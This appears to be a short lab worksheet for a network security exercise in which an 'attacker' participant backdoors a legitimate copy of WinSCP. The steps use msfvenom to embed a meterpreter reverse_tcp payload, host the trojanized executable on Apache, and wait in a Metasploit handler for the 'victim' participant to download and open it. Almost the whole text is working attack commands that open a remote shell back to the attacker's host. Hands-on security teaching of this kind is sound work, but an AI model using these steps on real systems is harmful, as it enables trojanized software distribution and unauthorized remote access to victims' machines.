**Summary**:
 Used a legitimate program and added a backdoor to it in order to get remote access to anyone who downloads and opens the program

**Preparation**:
Ensure Person 1 Windows 7 system is on her *LAN* segment.

Person 2, put your Kali network adapter on the NETSEC-WAN segment.

make a note of Person 2's IP address.

Person 2, download the original version of WinSCP to your Kali workstation:  [https://tinyurl.com/2nvuxe7m ](https://tinyurl.com/2nvuxe7m )

**Steps**:

Person 2: cd ~/Downloads & then type ls
(check to see if WinSCP is there)

Person 2: msfvenom  -x  WinSCP.exe  -p  windows/meterpreter/reverse_tcp  LHOST=X.X.X.X LPORT=8080  -f  exe  -o  WinSCP-3.8.5.exe

Person 2: sudo cp WinSCP-3.8.5.exe /var/www/html

Person 2: sudo service apache2 start

Person 2: sudo service apache2 status

Person 2: 
msfconsole
use exploit/multi/handler 
set PAYLOAD windows/meterpreter/reverse_tcp 
set LHOST X.X.X.X
set LPORT 8080
exploit

Person 1: go to http://X.X.X.X/WinSCP-3.8.5.exe

Person 1: open the download

[Guide](https://docs.google.com/document/d/1H-UP20kA2V46aPtNbcMP4iHkW8g5_876y2nYlzmh-0w/edit#)




